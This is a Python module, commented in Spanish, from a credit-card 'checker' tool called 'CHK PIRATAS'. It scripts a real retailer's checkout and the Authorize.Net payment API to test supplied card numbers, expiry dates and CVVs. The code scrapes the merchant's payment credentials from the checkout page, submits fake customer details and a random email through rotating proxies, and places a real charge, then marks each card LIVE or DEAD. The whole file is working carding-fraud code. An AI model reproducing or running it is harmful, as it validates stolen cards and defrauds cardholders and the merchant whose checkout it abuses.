"""
Gate de Authorize.Net — CHK PIRATAS.
Flujo:
  1.  GET  actioncamera.com/                     → warm-up sesión
  2.  GET  actioncamera.com/shop/.../producto    → extraer merchandise_id y return_to_url
  3.  POST elysium.mydakis.com/items             → añadir al carrito (retailer_guid y session_id extraídos)
  4.  GET  actioncamera.com/cart                 → visitar carrito
  5.  GET  actioncamera.com/checkout             → extraer token_id Accept.js + AZ_AUTH_NET_NAME + clientKey
  6.  GET  elysium.mydakis.com/shopping_cart     → estado del carrito
  7.  GET  js.authorize.net/v1/Accept.js         → cargar SDK
  8.  PUT  elysium.mydakis.com/customer          → datos del cliente
  9.  PUT  elysium.mydakis.com/customer/address/billing  → dirección
  10. PUT  elysium.mydakis.com/customer/address/shipping → dirección
  11. OPTIONS Authorize.Net API                  → preflight
  12. POST api2.authorize.net/xml/v1/request.api → tokenización → dataValue
  13. PUT  elysium.mydakis.com/shopping_cart     → canal Mobile
  14. POST elysium.mydakis.com/payment/process   → resultado final
"""
import asyncio
import json
import random
import re
import string

import requests
from bs4 import BeautifulSoup

from app.core.config import settings
from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult

logger = get_logger("gates.authorize")

UA_DEFAULT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36"

URL_AC      = "https://www.actioncamera.com"
URL_ELYSIUM = "https://elysium.mydakis.com"
URL_AZ_API  = "https://api2.authorize.net/xml/v1/request.api"
URL_ACCEPT  = "https://js.authorize.net/v1/Accept.js"

BASE_SEC_CH = {
    "sec-ch-ua": '"Not(A:Brand";v="8", "Chromium";v="144", "Google Chrome";v="144"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
}

# Datos de cliente para el checkout (fijos, no necesitan config)
FIRST_NAME = "Juan"
LAST_NAME  = "Romo"
ADDR1      = "1951 Pinnickinnick Street"
CITY       = "Nuevo Brunswick"
POSTAL     = "08901"
COUNTRY    = "US"
STATE      = "NJ"
PHONE      = "732-851-1536"
DATA_DESCRIPTOR = "COMMON.ACCEPT.INAPP.PAYMENT"

# Producto conocido de ActionCamera (hardcoded — es el producto del sitio)
KNOWN_PRODUCT_URL = "/shop/litra-litratorch-soft-box-adapter/eff52380-8996-0138-9b4a-00163ecd2826"
KNOWN_MERCHANDISE_ID = "eff52380-8996-0138-9b4a-00163ecd2826"

# Fallback token_id en caso de que no se encuentre en el HTML
FALLBACK_TOKEN_ID = "39879674-de0d-314c-9928-0d5bf18c0c11"


def _gen_email() -> str:
    u = "".join(random.choices(string.ascii_lowercase + string.digits, k=random.randint(8, 12)))
    return f"{u}@gmail.com"


def _json_headers(referer: str) -> dict:
    return {
        "Accept": "application/json",
        "Accept-Language": "es-ES,es;q=0.9",
        "Content-Type": "application/json",
        "Origin": URL_AC,
        "Referer": referer,
        "User-Agent": UA_DEFAULT,
        **BASE_SEC_CH,
    }


def _html_headers(referer: str) -> dict:
    return {
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "es-ES,es;q=0.9",
        "User-Agent": UA_DEFAULT,
        "Referer": referer,
        **BASE_SEC_CH,
    }


def _extract_from_checkout(html: str) -> dict:
    """
    Extrae del HTML del checkout de ActionCamera:
      - token_id (UUID para Accept.js)
      - az_name  (merchantAuthentication.name de Authorize.Net)
      - az_key   (clientKey de Authorize.Net)
      - retailer_guid
      - session_id
    """
    result = {}
    soup   = BeautifulSoup(html, "html.parser")

    # ── token_id (UUID para Accept.js) ──
    for script in soup.find_all("script"):
        src = script.string or ""
        if any(kw in src for kw in ["AcceptUI", "Accept.dispatch", "authorizeNet", "clientKey", "apiLoginID"]):
            # UUID en el JS
            uuids = re.findall(
                r'["\']([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})["\']',
                src,
            )
            if uuids:
                result["token_id"] = uuids[0]

            # az_name (apiLoginID / merchantId)
            for key_pattern in [r'"apiLoginID"\s*:\s*"([^"]+)"', r'"merchantId"\s*:\s*"([^"]+)"',
                                 r"apiLoginID['\"]?\s*:\s*['\"]([^'\"]+)"]:
                m = re.search(key_pattern, src)
                if m:
                    result["az_name"] = m.group(1)
                    break

            # clientKey
            m = re.search(r'"clientKey"\s*:\s*"([^"]+)"', src)
            if m:
                result["az_key"] = m.group(1)

    # ── retailer_guid ──
    m = re.search(r'"retailer_guid"\s*:\s*"([^"]+)"', html)
    if not m:
        m = re.search(r'retailer_guid[=\s:]+["\']?([0-9a-f\-]{36})', html)
    if m:
        result["retailer_guid"] = m.group(1)

    # ── session_id ──
    m = re.search(r'"session_id"\s*:\s*"([^"]+)"', html)
    if not m:
        m = re.search(r'session_id[=\s:]+["\']?([A-Za-z0-9\-_]+)', html)
    if m:
        result["session_id"] = m.group(1)

    # Input hidden fallbacks
    for inp in soup.find_all("input", {"type": "hidden"}):
        name  = inp.get("name", "")
        value = inp.get("value", "")
        if not value:
            continue
        if name == "retailer_guid":
            result.setdefault("retailer_guid", value)
        elif name == "session_id":
            result.setdefault("session_id", value)
        elif re.match(r'^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$', value):
            result.setdefault("token_id", value)

    return result


def _sync_check(cc: str, month: str, year: str, cvv: str) -> CheckResult:
    gate_name = "Authorize"
    from app.services.proxy_manager import proxy_manager
    session   = requests.Session()
    _proxy    = proxy_manager.get_proxy() if proxy_manager.is_loaded else None
    if _proxy:
        session.proxies.update(_proxy.as_dict)
    email     = _gen_email()
    year_fmt  = year[-2:] if len(year) == 4 else year

    merchandise_id  = KNOWN_MERCHANDISE_ID
    return_to_url   = f"{KNOWN_PRODUCT_URL}?variation={merchandise_id}"

    addr_payload = {
        "firstname":   FIRST_NAME, "lastname":    LAST_NAME,
        "company":     None,       "address1":    ADDR1,
        "city":        CITY,       "postal_code": POSTAL,
        "country":     COUNTRY,    "state":       STATE,
    }

    try:
        # ── PASO 1: GET home (warm-up) ─────────────────────────────────────
        logger.debug("[Authorize] Paso 1: GET home")
        session.get(f"{URL_AC}/", headers=_html_headers(URL_AC + "/"), timeout=20)

        # ── PASO 2: GET producto ──────────────────────────────────────────
        logger.debug("[Authorize] Paso 2: GET producto")
        session.get(f"{URL_AC}{KNOWN_PRODUCT_URL}", headers=_html_headers(URL_AC + "/"), timeout=20)

        # ── PASO 3: POST Elysium items → añadir carrito ───────────────────
        # retailer_guid y session_id se obtendrán del checkout (paso 5)
        # pero necesitamos un intento previo con valores desconocidos.
        # Primero visitamos el checkout para extraerlos, luego repetimos.
        logger.debug("[Authorize] Paso 3: GET checkout para extraer credenciales")
        r_checkout_pre = session.get(
            f"{URL_AC}/checkout",
            headers={**_html_headers(f"{URL_AC}/cart"), "Referer": f"{URL_AC}/cart"},
            timeout=20,
        )
        extracted = _extract_from_checkout(r_checkout_pre.text)

        retailer_guid  = extracted.get("retailer_guid", "")
        session_id_val = extracted.get("session_id", "")
        token_id       = extracted.get("token_id", FALLBACK_TOKEN_ID)
        az_name        = extracted.get("az_name") or settings.AZ_AUTH_NET_NAME
        az_key         = extracted.get("az_key") or settings.AZ_AUTH_NET_CLIENT_KEY

        # Validación mínima — az_name y az_key son imprescindibles para la tokenización
        if not az_name or not az_key:
            return CheckResult(
                status="ERROR",
                message="No se encontraron credenciales de Authorize.Net en el HTML. Configura AZ_AUTH_NET_NAME y AZ_AUTH_NET_CLIENT_KEY como fallback en .env",
                gate_name=gate_name, response_raw=r_checkout_pre.text[:300], cc_bin=cc[:6],
            )

        logger.debug(f"[Authorize] retailer_guid={retailer_guid[:12] if retailer_guid else 'N/A'} session_id={session_id_val[:12] if session_id_val else 'N/A'}")
        logger.debug(f"[Authorize] az_name={az_name} token_id={token_id[:12]}...")

        # ── PASO 4: POST Elysium items (con credenciales extraídas) ───────
        logger.debug("[Authorize] Paso 4: POST Elysium items")
        session.post(
            f"{URL_ELYSIUM}/items",
            headers=_json_headers(f"{URL_AC}/"),
            json={
                "retailer_guid": retailer_guid, "language": "en",
                "session_id":    session_id_val, "quantity": 1,
                "return_to_url": return_to_url,
                "merchandise_id": merchandise_id,
            },
            timeout=20,
        ).raise_for_status()

        # ── PASO 5: GET cart + checkout (estado correcto) ─────────────────
        session.get(f"{URL_AC}/cart", headers=_html_headers(f"{URL_AC}/"), timeout=20)
        r_checkout = session.get(
            f"{URL_AC}/checkout",
            headers={**_html_headers(f"{URL_AC}/cart"), "Referer": f"{URL_AC}/cart"},
            timeout=20,
        )
        r_checkout.raise_for_status()
        # Refrescar extracción con la respuesta actualizada
        extracted2 = _extract_from_checkout(r_checkout.text)
        token_id   = extracted2.get("token_id", token_id)

        # ── PASO 6: GET Elysium shopping_cart ─────────────────────────────
        logger.debug("[Authorize] Paso 6: GET shopping_cart")
        session.get(
            f"{URL_ELYSIUM}/shopping_cart",
            params={"retailer_guid": retailer_guid, "language": "en", "session_id": session_id_val},
            headers=_json_headers(f"{URL_AC}/"),
            timeout=20,
        )

        # ── PASO 7: Cargar Accept.js ───────────────────────────────────────
        logger.debug("[Authorize] Paso 7: GET Accept.js")
        session.get(URL_ACCEPT, headers={
            "accept": "*/*", "referer": f"{URL_AC}/", "user-agent": UA_DEFAULT,
        }, timeout=15)

        # ── PASO 8-10: Actualizar cliente y direcciones ────────────────────
        logger.debug("[Authorize] Pasos 8-10: Datos de cliente y direcciones")
        base_payload = {"retailer_guid": retailer_guid, "language": "en", "session_id": session_id_val}

        session.put(f"{URL_ELYSIUM}/customer", headers=_json_headers(f"{URL_AC}/"), json={
            **base_payload, "contact_lang": "en",
            "firstname": FIRST_NAME, "lastname": LAST_NAME,
            "email": email, "phone": PHONE, "allow_contact": True,
        }, timeout=20).raise_for_status()

        full_addr = {**base_payload, **addr_payload}
        session.put(f"{URL_ELYSIUM}/customer/address/billing",  headers=_json_headers(f"{URL_AC}/"), json=full_addr, timeout=20).raise_for_status()
        session.put(f"{URL_ELYSIUM}/customer/address/shipping", headers=_json_headers(f"{URL_AC}/"), json=full_addr, timeout=20).raise_for_status()

        # ── PASO 11: OPTIONS preflight ────────────────────────────────────
        requests.options(URL_AZ_API, headers={
            "Accept": "*/*", "Access-Control-Request-Headers": "content-type",
            "Access-Control-Request-Method": "POST", "Origin": URL_AC,
            "User-Agent": UA_DEFAULT,
        }, timeout=10)

        # ── PASO 12: Tokenización Authorize.Net ───────────────────────────
        logger.debug("[Authorize] Paso 12: Tokenización Authorize.Net")
        r_az = requests.post(
            URL_AZ_API,
            headers={
                "Accept": "*/*", "Content-Type": "application/json; charset=UTF-8",
                "Origin": URL_AC, "Referer": f"{URL_AC}/",
                "User-Agent": UA_DEFAULT, **BASE_SEC_CH,
            },
            json={
                "securePaymentContainerRequest": {
                    "merchantAuthentication": {"name": az_name, "clientKey": az_key},
                    "data": {
                        "type": "TOKEN", "id": token_id,
                        "token": {
                            "cardNumber":     cc,
                            "expirationDate": f"{month}{year_fmt}",
                            "cardCode":       cvv,
                            "zip":            POSTAL,
                            "fullName":       f"{FIRST_NAME} {LAST_NAME}",
                        },
                    },
                }
            },
            timeout=25,
        )
        az_text = r_az.text.lstrip("\ufeff")
        try:
            az_json = json.loads(az_text)
        except json.JSONDecodeError:
            return CheckResult(
                status="ERROR", message="Authorize.Net no devolvió JSON válido.",
                gate_name=gate_name, response_raw=az_text[:200], cc_bin=cc[:6],
            )

        messages    = az_json.get("messages", {})
        result_code = messages.get("resultCode", "N/A")
        msg_list    = messages.get("message", [])
        msg_text    = f"{msg_list[0].get('code', '')} - {msg_list[0].get('text', '')}" if msg_list else "Sin mensaje"

        if result_code != "Ok":
            err_code = msg_list[0].get("code", "") if msg_list else ""
            return CheckResult(
                status="DEAD", message=f"Authorize.Net: {msg_text}",
                gate_name=gate_name, response_raw=json.dumps(az_json)[:300],
                cc_bin=cc[:6], error_code=err_code,
            )

        data_value = az_json.get("opaqueData", {}).get("dataValue")
        if not data_value:
            return CheckResult(
                status="ERROR", message="No se obtuvo dataValue de Accept.js.",
                gate_name=gate_name, response_raw=json.dumps(az_json)[:300], cc_bin=cc[:6],
            )
        logger.debug(f"[Authorize] dataValue obtenido: {data_value[:20]}...")

        # ── PASO 13: Canal Mobile ─────────────────────────────────────────
        session.put(f"{URL_ELYSIUM}/shopping_cart", headers=_json_headers(f"{URL_AC}/"), json={
            **base_payload, "channel": "Mobile",
        }, timeout=20).raise_for_status()

        # ── PASO 14: Pago final ───────────────────────────────────────────
        logger.debug("[Authorize] Paso 14: Pago final")
        r_pay = session.post(
            f"{URL_ELYSIUM}/payment/process",
            headers=_json_headers(f"{URL_AC}/"),
            json={
                **base_payload,
                "accept_js_token": data_value,
                "data_descriptor":  DATA_DESCRIPTOR,
                "amount":           settings.AZ_AMOUNT,
            },
            timeout=25,
        )

        try:
            final_json = r_pay.json()
        except json.JSONDecodeError:
            return CheckResult(
                status="ERROR", message=f"Respuesta final no JSON (HTTP {r_pay.status_code}).",
                gate_name=gate_name, response_raw=r_pay.text[:200], cc_bin=cc[:6],
            )

        status_pago   = final_json.get("status", "N/A")
        details_pago  = final_json.get("details", final_json.get("message", "Sin detalles"))

        if r_pay.status_code == 200:
            if status_pago == "error" and "declined" in str(details_pago).lower():
                return CheckResult(
                    status="DEAD", message=f"Declinada: {details_pago}",
                    gate_name=gate_name, response_raw=json.dumps(final_json)[:300], cc_bin=cc[:6],
                )
            if status_pago == "success" or "approved" in str(final_json).lower():
                return CheckResult(
                    status="LIVE", message=f"Transacción EXITOSA: {details_pago}",
                    gate_name=gate_name, response_raw=json.dumps(final_json)[:300], cc_bin=cc[:6],
                )
            return CheckResult(
                status="DEAD", message=f"{status_pago} - {details_pago}",
                gate_name=gate_name, response_raw=json.dumps(final_json)[:300], cc_bin=cc[:6],
            )
        return CheckResult(
            status="ERROR", message=f"HTTP {r_pay.status_code}: {details_pago}",
            gate_name=gate_name, response_raw=json.dumps(final_json)[:300], cc_bin=cc[:6],
        )

    except requests.exceptions.Timeout:
        return CheckResult(status="ERROR", message="Timeout en la conexión.",
                           gate_name=gate_name, response_raw="Timeout", cc_bin=cc[:6])
    except requests.exceptions.RequestException as e:
        return CheckResult(status="ERROR", message=f"Error de red: {str(e)[:100]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])
    except Exception as e:
        logger.exception(f"[Authorize] Error inesperado: {e}")
        return CheckResult(status="ERROR", message=f"{type(e).__name__}: {str(e)[:80]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])


class AuthorizeGate(BaseGate):
    @property
    def name(self) -> str:
        return "Authorize"

    @property
    def command(self) -> str:
        return "az"

    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await asyncio.to_thread(_sync_check, cc, month, year, cvv)
